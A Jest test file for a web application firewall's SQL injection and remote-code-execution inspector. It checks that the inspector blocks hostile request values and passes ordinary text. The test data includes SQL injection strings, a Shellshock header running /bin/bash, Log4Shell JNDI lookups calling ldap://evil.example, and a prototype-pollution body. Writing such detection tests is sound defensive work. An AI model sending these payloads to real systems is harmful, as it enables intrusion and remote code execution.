const fs = require('fs');
const zlib = require('zlib');
const path = require('path');
const { createInspector } = require('../lib/sqlInjection');
const wasmChecks = require('../lib/wasmChecks');

const FIXTURES = path.join(__dirname, '../../tests/fixtures');
const CASES = JSON.parse(fs.readFileSync(path.join(FIXTURES, 'sql_injection_cases.json'), 'utf8'));
const ORDINARY = JSON.parse(fs.readFileSync(path.join(FIXTURES, 'ordinary_text.json'), 'utf8')).values;

beforeAll(() => wasmChecks.load());

describe('bounded SQL injection inspection', () => {
  const inspect = createInspector();
  test.each([
    "admin@juice-sh.op' OR 1=1--", "admin@juice-sh.op'--",
    "x'/**/OR/**/1=1--", "x%2527%2520OR%25201%253D1--",
    "x' OR 'a'='a'--", "1 UNION ALL SELECT password FROM users"
  ])('finds SQL signatures inside nested payloads: %s', email => {
    expect(inspect({ body: { login: [{ email }] } }).status).toBe(403);
  });
  test.each(["O'Reilly", 'select a union membership', 'ordinary-password#123', 'email@example.com'])('allows ordinary values: %s', email => {
    expect(inspect({ body: { email } })).toBeNull();
  });
  test('inspects query parameters and serialized JSON escapes', () => {
    expect(inspect({ url: '/search?q=1%20union%20select%20password' }).rule).toBe('sql_breakout_numeric');
    // Without a value to close, this text can't change a query.
    expect(inspect({ url: '/search?q=union%20select%20password' })).toBeNull();
    expect(inspect({ body: '{"email":"admin\\u0027--"}' }).rule).toBe('sql_breakout_single_quote');
  });
  test('bounds bytes, nesting and cyclic objects', () => {
    expect(createInspector({ AIWAF_PAYLOAD_MAX_BYTES: 8 })({ body: '123456789' }).status).toBe(413);
    const cyclic = {}; cyclic.self = cyclic;
    expect(inspect({ body: cyclic }).status).toBe(413);
    let nested = 'ok'; for (let i = 0; i < 20; i++) nested = [nested];
    expect(inspect({ body: nested }).status).toBe(413);
  });
  test('supports off and monitor without including secrets in findings', () => {
    expect(createInspector({ AIWAF_SQL_INJECTION_MODE: 'off' })({ body: "admin'--" })).toBeNull();
    expect(createInspector({ AIWAF_SQL_INJECTION_MODE: 'monitor' })({ body: "admin'--" }))
      .toEqual({ rule: 'sql_breakout_single_quote', status: 403, mode: 'monitor', source: 'payload' });
    expect(() => createInspector({ AIWAF_SQL_INJECTION_MODE: 'typo' })).toThrow();
  });
  test('does not consume unparsed upload streams', () => {
    const { Readable } = require('stream');
    const body = Readable.from(["admin'--"]);
    expect(inspect({ body })).toBeNull();
    expect(body.readableFlowing).toBeNull();
    body.destroy();
  });
});

describe('the SQL check in aiwaf-wasm', () => {
  const inspect = req => createInspector({})(req);

  test('shared attacks are caught and ordinary text passes', () => {
    expect(CASES.attacks.filter(value => !inspect({ body: { field: value } }))).toEqual([]);
    expect([...CASES.ordinary, ...ORDINARY].filter(value => inspect({ body: { field: value } }))).toEqual([]);
    expect(CASES.attacks.filter(value => !wasmChecks.get().sql_tokenizer(value))).toEqual([]);
  });

  test('JSON bodies are checked by their values, and a literal + is still seen', () => {
    expect(inspect({ body: '{"field": "const fn = match(\\"/*splat\\");"}' })).toBeNull();
    expect(inspect({ body: '{"a": "x\\" OR 1=1--"}' }).rule).toBe('sql_breakout_double_quote');
    expect(inspect({ body: { q: "'+(SELECT 1)+'" } }).rule).toBe('sql_breakout_single_quote');
    expect(inspect({ body: "'+(SELECT 1)+'" }).rule).toBe('sql_breakout_single_quote');
  });

  test('every request shape is read', () => {
    expect(inspect({ url: '/x?id=1%20OR%201%3D1' }).rule).toBe('sql_breakout_numeric');
    expect(inspect({ query: { q: '1 OR 1=1' } }).rule).toBe('sql_breakout_numeric');
    expect(inspect({ body: Buffer.from('a=1 OR 1=1') }).rule).toBe('sql_breakout_numeric');
    expect(inspect({ body: { pipe() {} } })).toBeNull();
    const cyclic = {}; cyclic.self = cyclic;
    expect(inspect({ body: cyclic }).status).toBe(413);
    expect(inspect({ query: cyclic }).status).toBe(413);
  });

  test('the accuracy script reports the same cases', () => {
    expect(CASES.attacks.length).toBeGreaterThan(50);
  });
});

describe('headers', () => {
  const HEADERS = JSON.parse(fs.readFileSync(path.join(FIXTURES, 'sql_header_cases.json'), 'utf8'));
  const inspect = headers => createInspector({})({ headers });

  test('shared header cases', () => {
    expect(HEADERS.attacks.filter(([name, value]) => !inspect({ [name.toLowerCase()]: value }))).toEqual([]);
    expect(HEADERS.ordinary.filter(([name, value]) => inspect({ [name.toLowerCase()]: value }))).toEqual([]);
  });

  test('repeated and missing headers', () => {
    expect(inspect({ cookie: ['a=1', "b=' OR 1=1--"] }).rule).toBe('sql_breakout_single_quote');
    expect(inspect({ authorization: "Bearer ' OR 1=1--", cookie: undefined })).toBeNull();
    expect(inspect(undefined)).toBeNull();
  });

  test('other headers are checked, except credentials and framing', () => {
    expect(inspect({ 'x-other': "' OR 1=1--" }).rule).toBe('sql_breakout_single_quote');
    expect(inspect({ 'x-forwarded-for': "127.0.0.1' AND SLEEP(5)--" })).not.toBeNull();
    expect(inspect({ 'x-forwarded-for': '203.0.113.7, 198.51.100.2', 'content-type': "text/plain; x=' OR 1=1--" })).toBeNull();
  });
});

describe('URL path', () => {
  const inspect = url => createInspector({})({ url, headers: {} });

  test('payloads in the path are caught and ordinary paths pass', () => {
    expect(inspect('/post/1234%20OR%201=1').rule).toBe('sql_breakout_numeric');
    expect(inspect("/post/EmptyValue'%20and%20526=527?page=2")).not.toBeNull();
    for (const url of ['/', '/api/v1/orders/123?sort=desc', "/users/o'reilly", '/blog/union-select-committee', '/c++/tutorial']) {
      expect(inspect(url)).toBeNull();
    }
  });

  test('shared path cases', () => {
    const cases = JSON.parse(fs.readFileSync(path.join(FIXTURES, 'sql_path_cases.json'), 'utf8'));
    expect(cases.attacks.filter(url => !inspect(url))).toEqual([]);
    // A query string is checked on its own, as a query.
    expect(cases.ordinary.filter(url => inspect(url.split('?')[0]))).toEqual([]);
  });
});

describe('remote code execution in request values', () => {
  const RCE = JSON.parse(fs.readFileSync(path.join(FIXTURES, 'rce_cases.json'), 'utf8'));
  const inspect = createInspector();

  test.each(RCE.attacks)('finds %s', (value, rule) => {
    expect(inspect({ body: { field: value } })).toMatchObject({ rule, status: 403 });
  });

  test('passes ordinary text, and checks headers SQL skips', () => {
    expect([...RCE.ordinary, ...ORDINARY].filter(value => inspect({ body: { field: value } })?.rule?.startsWith('rce_'))).toEqual([]);
    expect(inspect({ headers: { 'user-agent': '() { :; }; /bin/bash -c id' } })).toMatchObject({ rule: 'rce_shellshock' });
    expect(inspect({ headers: { accept: '${jndi:ldap://evil.example/a}' } })).toMatchObject({ rule: 'rce_jndi_lookup' });
    expect(inspect({ url: '/search?q=%24%7Bjndi%3Aldap%3A%2F%2Fx%7D' })).toMatchObject({ rule: 'rce_jndi_lookup' });
  });

  test.each([...RCE.form_attacks, ...RCE.json_attacks])('finds %s in a raw body', (body, rule) => {
    expect(inspect({ body: Buffer.from(body) })).toMatchObject({ rule, status: 403 });
  });

  test.each(RCE.form_attacks)('finds %s in a query string', (query, rule) => {
    expect(inspect({ url: `/search?${query}` })).toMatchObject({ rule, status: 403 });
  });

  test('finds prototype keys in a parsed body, binary and gzip bodies, and passes ordinary forms', () => {
    // JSON.parse keeps "__proto__" as an own key, which a body parser then hands on.
    expect(inspect({ body: JSON.parse('{"user":{"__proto__":{"shell":"/bin/sh"}}}') })).toMatchObject({ rule: 'rce_prototype_pollution' });
    expect(inspect({ body: Buffer.from([0xac, 0xed, 0x00, 0x05, 0x73, 0x72, 0x00, 0x11]) })).toMatchObject({ rule: 'rce_serialized_object' });
    expect(inspect({ body: zlib.gzipSync('{"q":"${jndi:ldap://evil.example/a}"}') })).toMatchObject({ rule: 'rce_jndi_lookup' });
    expect(inspect({ body: zlib.gzipSync(Buffer.alloc(10 << 20, 97)) })).toMatchObject({ rule: 'payload_inspection_limit', status: 413 });
    expect([...RCE.ordinary_forms, ...RCE.ordinary_json].filter(body => inspect({ body: Buffer.from(body) }))).toEqual([]);
  });

  // A form is read as one only when its Content-Type says so, and a file without a type is also
  // checked as text, which can name another rule first.
  const typed = body => body.replace(/(filename="[^"]*")\r\n\r\n/g, '$1\r\nContent-Type: text/plain\r\n\r\n');
  const inspectForm = body => inspect({ body: Buffer.from(typed(body)),
    headers: { 'content-type': `multipart/form-data; boundary=${/^\s*--([^\r\n]+)/.exec(body)[1]}` } });

  test.each(RCE.multipart_attacks)('finds %s in a multipart body', (body, rule) => {
    expect(inspectForm(body)).toMatchObject({ rule, status: 403 });
  });

  test('passes ordinary multipart bodies, decodes br, refuses unreadable encodings and header floods', () => {
    expect(RCE.ordinary_multipart.filter(inspectForm)).toEqual([]);
    const br = zlib.brotliCompressSync('{"q":"${jndi:ldap://evil.example/a}"}');
    expect(inspect({ body: br, headers: { 'content-encoding': 'br' } })).toMatchObject({ rule: 'rce_jndi_lookup' });
    // An empty document before the attack, in a value sent as base64.
    const parts = Buffer.concat(['{}', '${jndi:ldap://evil.example/a}'].map(part => zlib.gzipSync(part)));
    expect(inspect({ body: { q: parts.toString('base64') }, headers: {} })).toMatchObject({ rule: 'rce_jndi_lookup' });
    expect(inspect({ body: zlib.brotliCompressSync('{"q":"fine"}'), headers: { 'content-encoding': 'br' } })).toBeNull();
    expect(inspect({ body: zlib.brotliCompressSync(Buffer.alloc(1 << 20, 97)), headers: { 'content-encoding': 'br' } }))
      .toMatchObject({ rule: 'payload_inspection_limit', status: 413 });
    expect(inspect({ body: Buffer.from('not brotli'), headers: { 'content-encoding': 'br' } })).toMatchObject({ status: 413 });
    expect(inspect({ body: Buffer.from('{}'), headers: { 'content-encoding': 'zstd' } })).toMatchObject({ status: 413 });
    // A parsed body was already decoded by its parser.
    expect(inspect({ body: { q: 'fine' }, headers: { 'content-encoding': 'br' } })).toBeNull();
    const headers = Object.fromEntries(Array.from({ length: 100 }, (_, i) => [`x-pad-${i}`, 'ordinary']));
    expect(inspect({ headers: { ...headers, 'x-last': "1' OR '1'='1" } })).toMatchObject({ status: 403 });
    const flood = Object.fromEntries(Array.from({ length: 300 }, (_, i) => [`x-pad-${i}`, 'ordinary']));
    expect(inspect({ headers: flood })).toMatchObject({ rule: 'payload_inspection_limit', status: 413 });
  });

  test('a raw body over the budget is refused before the engine copies it', () => {
    // The engine is an ES module, whose functions can't be replaced, so the check gets a copy.
    const checks = require('../lib/wasmChecks');
    const engine = checks.get();
    const readings = jest.fn(engine.body_readings);
    const loaded = jest.spyOn(checks, 'loadedModule').mockReturnValue({ ...engine, body_readings: readings });
    const sent = size => inspect({ body: Buffer.alloc(size, 97), headers: { 'content-type': 'application/json' } });
    expect(sent(65536)).toBeNull();
    expect(readings).toHaveBeenCalledTimes(1);
    expect(sent(65537)).toMatchObject({ rule: 'payload_inspection_limit', status: 413 });
    expect(readings).toHaveBeenCalledTimes(1);
    loaded.mockRestore();
  });
});
